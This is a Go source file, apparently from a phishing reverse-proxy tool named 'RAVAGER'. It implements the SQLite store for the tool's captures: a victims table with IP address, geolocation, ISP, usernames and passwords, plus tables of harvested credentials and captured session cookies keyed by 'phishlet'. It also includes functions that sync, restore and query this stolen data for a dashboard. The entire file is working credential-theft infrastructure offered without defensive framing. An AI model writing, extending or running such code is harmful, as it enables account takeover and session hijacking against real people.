// ── proxy/sqlite.go ──────────────────────────────────────────
package proxy

import (
	"database/sql"
	"encoding/json"
	"fmt"
	"log"
	"os"
	"path/filepath"
	"time"

	_ "modernc.org/sqlite"
)

// sqliteSchema is the durable store behind the JSONL ledgers. The JSONL files
// stay the human-readable mirror; SQLite is what the dashboard queries and what
// survives a crash mid-append.
const sqliteSchema = `
CREATE TABLE IF NOT EXISTS victims (
	id             TEXT PRIMARY KEY,
	name           TEXT NOT NULL DEFAULT '',
	ip             TEXT NOT NULL DEFAULT '',
	country        TEXT NOT NULL DEFAULT '',
	country_code   TEXT NOT NULL DEFAULT '',
	city           TEXT NOT NULL DEFAULT '',
	isp            TEXT NOT NULL DEFAULT '',
	lat            REAL NOT NULL DEFAULT 0,
	lon            REAL NOT NULL DEFAULT 0,
	user_agent     TEXT NOT NULL DEFAULT '',
	first_seen     TEXT NOT NULL DEFAULT '',
	last_seen      TEXT NOT NULL DEFAULT '',
	username       TEXT NOT NULL DEFAULT '',
	password       TEXT NOT NULL DEFAULT '',
	custom         TEXT NOT NULL DEFAULT '{}',
	phishlet       TEXT NOT NULL DEFAULT '',
	tokens         TEXT NOT NULL DEFAULT '[]',
	epoch          INTEGER NOT NULL DEFAULT 0,
	reported_epoch INTEGER NOT NULL DEFAULT 0
);

CREATE TABLE IF NOT EXISTS credentials (
	id         INTEGER PRIMARY KEY AUTOINCREMENT,
	timestamp  TEXT NOT NULL,
	victim_id  TEXT NOT NULL,
	username   TEXT NOT NULL DEFAULT '',
	password   TEXT NOT NULL DEFAULT '',
	custom     TEXT NOT NULL DEFAULT '{}',
	ip         TEXT NOT NULL DEFAULT '',
	user_agent TEXT NOT NULL DEFAULT '',
	url        TEXT NOT NULL DEFAULT '',
	phishlet   TEXT NOT NULL DEFAULT ''
);
CREATE INDEX IF NOT EXISTS idx_credentials_victim ON credentials(victim_id);
CREATE INDEX IF NOT EXISTS idx_credentials_time ON credentials(timestamp);

CREATE TABLE IF NOT EXISTS sessions (
	id        INTEGER PRIMARY KEY AUTOINCREMENT,
	timestamp TEXT NOT NULL,
	victim_id TEXT NOT NULL,
	domain    TEXT NOT NULL DEFAULT '',
	name      TEXT NOT NULL DEFAULT '',
	value     TEXT NOT NULL DEFAULT '',
	expires   TEXT NOT NULL DEFAULT '',
	ip        TEXT NOT NULL DEFAULT '',
	phishlet  TEXT NOT NULL DEFAULT ''
);
CREATE INDEX IF NOT EXISTS idx_sessions_victim ON sessions(victim_id);
CREATE INDEX IF NOT EXISTS idx_sessions_time ON sessions(timestamp);

CREATE TABLE IF NOT EXISTS meta (
	key   TEXT PRIMARY KEY,
	value TEXT NOT NULL DEFAULT ''
);
`

// openSQLite opens (or creates) the state database under dir. It is called
// from NewDataStore; a failure is logged and the store keeps running on JSONL
// alone so a broken database never takes the proxy down.
func openSQLite(dir string) *sql.DB {
	if dir == "" {
		return nil
	}
	if err := os.MkdirAll(dir, 0o700); err != nil {
		log.Printf("[RAVAGER] sqlite mkdir: %v", err)
		return nil
	}
	path := filepath.Join(dir, "ravager.db")
	db, err := sql.Open("sqlite", path+"?_pragma=journal_mode(WAL)&_pragma=busy_timeout(5000)&_pragma=foreign_keys(1)")
	if err != nil {
		log.Printf("[RAVAGER] sqlite open: %v", err)
		return nil
	}
	// One writer is the simplest way to keep SQLite happy under the proxy's
	// concurrent capture path. modernc's driver serialises on the connection.
	db.SetMaxOpenConns(1)
	// No idle connection is kept, so the database file is not held open
	// between writes and a caller that never calls Close still releases it.
	db.SetMaxIdleConns(0)
	if _, err := db.Exec(sqliteSchema); err != nil {
		log.Printf("[RAVAGER] sqlite schema: %v", err)
		db.Close()
		return nil
	}
	// Older databases predate the map coordinates and the completion flag; add
	// the columns in place. A duplicate-column error on an already-migrated
	// table is harmless.
	for _, col := range []string{"lat", "lon"} {
		db.Exec("ALTER TABLE victims ADD COLUMN " + col + " REAL NOT NULL DEFAULT 0")
	}
	db.Exec("ALTER TABLE victims ADD COLUMN complete INTEGER NOT NULL DEFAULT 0")
	return db
}

// syncVictimLocked upserts one victim row. Callers hold ds.mu.
func (ds *DataStore) syncVictimLocked(v *Victim) {
	if ds.db == nil || v == nil {
		return
	}
	custom, _ := json.Marshal(v.Custom)
	tokens, _ := json.Marshal(v.Tokens)
	_, err := ds.db.Exec(`INSERT INTO victims
		(id,name,ip,country,country_code,city,isp,lat,lon,user_agent,first_seen,last_seen,username,password,custom,phishlet,tokens,epoch,complete,reported_epoch)
		VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)
		ON CONFLICT(id) DO UPDATE SET
			name=excluded.name, ip=excluded.ip, country=excluded.country,
			country_code=excluded.country_code, city=excluded.city, isp=excluded.isp,
			lat=excluded.lat, lon=excluded.lon,
			user_agent=excluded.user_agent, first_seen=excluded.first_seen,
			last_seen=excluded.last_seen, username=excluded.username,
			password=excluded.password, custom=excluded.custom,
			phishlet=excluded.phishlet, tokens=excluded.tokens,
			epoch=excluded.epoch, complete=excluded.complete, reported_epoch=excluded.reported_epoch`,
		v.ID, v.Name, v.IP, v.Country, v.CountryCode, v.City, v.ISP, v.Lat, v.Lon, v.UserAgent,
		v.FirstSeen.Format(time.RFC3339Nano), v.LastSeen.Format(time.RFC3339Nano),
		v.Username, v.Password, string(custom), v.Phishlet, string(tokens),
		v.Epoch, boolToInt(v.Complete), v.ReportedEpoch)
	if err != nil {
		log.Printf("[RAVAGER] sqlite victim %s: %v", v.ID, err)
	}
}

// syncAllVictimsLocked mirrors the whole in-memory victim set into SQLite.
// Callers hold ds.mu.
func (ds *DataStore) syncAllVictimsLocked() {
	if ds.db == nil {
		return
	}
	for _, id := range ds.order {
		if v, ok := ds.victims[id]; ok {
			ds.syncVictimLocked(v)
		}
	}
	// Drop rows for victims that were merged or deleted in memory.
	rows, err := ds.db.Query("SELECT id FROM victims")
	if err != nil {
		return
	}
	var stale []string
	for rows.Next() {
		var id string
		if rows.Scan(&id) == nil {
			if _, ok := ds.victims[id]; !ok {
				stale = append(stale, id)
			}
		}
	}
	rows.Close()
	for _, id := range stale {
		ds.db.Exec("DELETE FROM victims WHERE id = ?", id)
	}
}

// deleteVictimSQLite removes a victim and its child rows. Callers hold ds.mu.
func (ds *DataStore) deleteVictimSQLite(id string) {
	if ds.db == nil {
		return
	}
	ds.db.Exec("DELETE FROM victims WHERE id = ?", id)
	ds.db.Exec("DELETE FROM credentials WHERE victim_id = ?", id)
	ds.db.Exec("DELETE FROM sessions WHERE victim_id = ?", id)
}

// sqliteCredential appends one credential row. Callers hold ds.mu.
func (ds *DataStore) sqliteCredential(rec credentialRecord) {
	if ds.db == nil {
		return
	}
	custom, _ := json.Marshal(rec.Custom)
	_, err := ds.db.Exec(`INSERT INTO credentials
		(timestamp,victim_id,username,password,custom,ip,user_agent,url,phishlet)
		VALUES (?,?,?,?,?,?,?,?,?)`,
		rec.Timestamp.Format(time.RFC3339Nano), rec.VictimID, rec.Username,
		rec.Password, string(custom), rec.IP, rec.UserAgent, rec.URL, rec.Phishlet)
	if err != nil {
		log.Printf("[RAVAGER] sqlite credential: %v", err)
	}
}

// sqliteSession appends one captured-cookie row. Callers hold ds.mu.
func (ds *DataStore) sqliteSession(rec sessionRecord) {
	if ds.db == nil {
		return
	}
	_, err := ds.db.Exec(`INSERT INTO sessions
		(timestamp,victim_id,domain,name,value,expires,ip,phishlet)
		VALUES (?,?,?,?,?,?,?,?)`,
		rec.Timestamp.Format(time.RFC3339Nano), rec.VictimID, rec.Domain,
		rec.Name, rec.Value, rec.Expires.Format(time.RFC3339Nano), rec.IP, rec.Phishlet)
	if err != nil {
		log.Printf("[RAVAGER] sqlite session: %v", err)
	}
}

// loadSQLiteVictims reads the victims table when the JSONL ledger is empty, so
// a database-only state (or a fresh clone with a copied ravager.db) still
// restores every capture.
func (ds *DataStore) loadSQLiteVictims() int {
	if ds.db == nil {
		return 0
	}
	rows, err := ds.db.Query(`SELECT id,name,ip,country,country_code,city,isp,lat,lon,user_agent,
		first_seen,last_seen,username,password,custom,phishlet,tokens,epoch,complete,reported_epoch FROM victims`)
	if err != nil {
		log.Printf("[RAVAGER] sqlite load: %v", err)
		return 0
	}
	defer rows.Close()
	n := 0
	for rows.Next() {
		var v Victim
		var first, last, custom, tokens string
		var complete int
		if err := rows.Scan(&v.ID, &v.Name, &v.IP, &v.Country, &v.CountryCode, &v.City, &v.ISP, &v.Lat, &v.Lon,
			&v.UserAgent, &first, &last, &v.Username, &v.Password, &custom, &v.Phishlet,
			&tokens, &v.Epoch, &complete, &v.ReportedEpoch); err != nil {
			continue
		}
		v.Complete = complete != 0
		v.FirstSeen, _ = time.Parse(time.RFC3339Nano, first)
		v.LastSeen, _ = time.Parse(time.RFC3339Nano, last)
		json.Unmarshal([]byte(custom), &v.Custom)
		if v.Custom == nil {
			v.Custom = map[string]string{}
		}
		json.Unmarshal([]byte(tokens), &v.Tokens)
		v.tokenIdx = make(map[string]int, len(v.Tokens))
		for i, t := range v.Tokens {
			v.tokenIdx[t.Domain+"|"+t.Name] = i
		}
		if v.ID == "" {
			continue
		}
		if _, exists := ds.victims[v.ID]; exists {
			continue
		}
		ds.victims[v.ID] = &v
		ds.order = append(ds.order, v.ID)
		if v.Username != "" {
			ds.byEmail[identityKey(v.Phishlet, v.Username)] = &v
		}
		n++
	}
	if n > 0 {
		log.Printf("[RAVAGER] restored %d victims from sqlite", n)
	}
	return n
}

// SQLitePath reports the database file for the dashboard status panel.
func SQLitePath(dir string) string {
	if dir == "" {
		return ""
	}
	return filepath.Join(dir, "ravager.db")
}

// SQLiteStats returns row counts for the dashboard, or nil when no database is
// open.
func (ds *DataStore) SQLiteStats() map[string]int {
	ds.mu.Lock()
	db := ds.db
	ds.mu.Unlock()
	if db == nil {
		return nil
	}
	out := map[string]int{}
	for _, tbl := range []string{"victims", "credentials", "sessions"} {
		var n int
		if err := db.QueryRow("SELECT COUNT(*) FROM " + tbl).Scan(&n); err == nil {
			out[tbl] = n
		}
	}
	return out
}

// SQLiteQueryCredentials returns the most recent credential rows for a victim.
func (ds *DataStore) SQLiteQueryCredentials(victimID string, limit int) []credentialRecord {
	ds.mu.Lock()
	db := ds.db
	ds.mu.Unlock()
	if db == nil {
		return nil
	}
	if limit <= 0 {
		limit = 100
	}
	rows, err := db.Query(`SELECT timestamp,victim_id,username,password,custom,ip,user_agent,url,phishlet
		FROM credentials WHERE victim_id = ? ORDER BY id DESC LIMIT ?`, victimID, limit)
	if err != nil {
		return nil
	}
	defer rows.Close()
	var out []credentialRecord
	for rows.Next() {
		var r credentialRecord
		var ts, custom string
		if rows.Scan(&ts, &r.VictimID, &r.Username, &r.Password, &custom, &r.IP, &r.UserAgent, &r.URL, &r.Phishlet) != nil {
			continue
		}
		r.Timestamp, _ = time.Parse(time.RFC3339Nano, ts)
		json.Unmarshal([]byte(custom), &r.Custom)
		out = append(out, r)
	}
	return out
}

// Close releases the database handle.
func (ds *DataStore) Close() {
	ds.mu.Lock()
	db := ds.db
	ds.db = nil
	ds.mu.Unlock()
	if db != nil {
		db.Close()
	}
}

func boolToInt(b bool) int {
	if b {
		return 1
	}
	return 0
}

var _ = fmt.Sprintf
